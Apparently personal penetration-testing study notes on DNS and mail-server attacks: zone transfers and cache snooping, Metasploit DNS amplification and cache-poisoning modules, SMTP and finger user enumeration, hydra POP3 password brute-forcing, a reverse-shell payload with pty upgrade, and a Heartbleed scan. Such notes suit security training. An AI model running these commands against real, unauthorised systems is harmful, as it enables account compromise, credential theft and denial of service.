![[Pasted image 20251027204641.png]]

1.
whois <domain-name>

2.
recon-ng/brute_hosts
options set SOURCE <domain-name>
show domains
db insert domains <domain-name>~
run
show hosts

3.
host -> host <domain-name>
host <ip>

4.
dig
dig @<ip> <domain> <record-type>
dig @<ip> chaos version.bind TXT
dig @<ip> <domain> AXFR
dig @<ip> nu.edu.pk SOA

dnsrecon/dnsenum/fierce

5.
DNS Amplification (ANY record)

6.
Metasploit
msfconsole
show exploits
search dns_amp
show info

bind_tkey modules -> ddos

dnsspoof -> tools

bailiwicked -> dns cache poisoning -> bailiwicked_domain module in metasploit

dns cache snooping -> norecursive



**mail server**
nmap -sT -A -vv -n -Pn <ip> -p- -oN mailserver_results.txt
nc <ip> <port>(25) -> banner grabbing
HELO me
MAIL FROM: me@mydomain.com
RCPT TO: randomemployee@company.com
HELP
EXPN <username> -> expand username to mail address
VRFY <username> 

The issue with these POP services is that they often do not honor an account lock-out policy. In other words, if a user enters their password incorrectly a number of times, nothing happens. They can keep going until they get it right. Wherever you see this kind of behavior, there is an opportunity for a brute-force attack.

When performing a brute-force attack, first test passwords only against a single user to make sure that you are not going to lock out many users at once. It is often best to conduct this type of testing once all other avenues have been exhausted. Hackers who brute-force Active Directory systems on a Monday morning can cause quite a headache by “locking out” accounts with password-guessing attacks. When such an attack occurred against the British government's email servers, for example, it made the news headlines as it identified security lapses in the handling of parliamentary email. MPs discovered their accounts had been locked out and disabled after attackers attempted to guess passwords for government email accounts.

finger -> nc <ip> 79
admin
johnk

for name in `cat ./wordlists/names_short.txt`; do for surname in {a..z}; do echo $name$surname; done; done > usernames.txt

cat usernames.txt | parallel -j 1 finger {}@<ip>
cat usernames.txt | parallel -j 1 finger {}@<ip> | grep -v "no such user."

hydra -L realusers.txt -P ./wordlists/weak_passwords.txt <ip> pop3

nmap --script=smtp-* <ip> -p 25


heap overflow bug -> payload reverse_perl
python -c "import pty; pty.spawn('/bin/bash')"

heartbleed bug -> nmap -p 443,80 --script=ssl-heartbleed 172.16.51.134
metasploit -> openssl_heartbleed

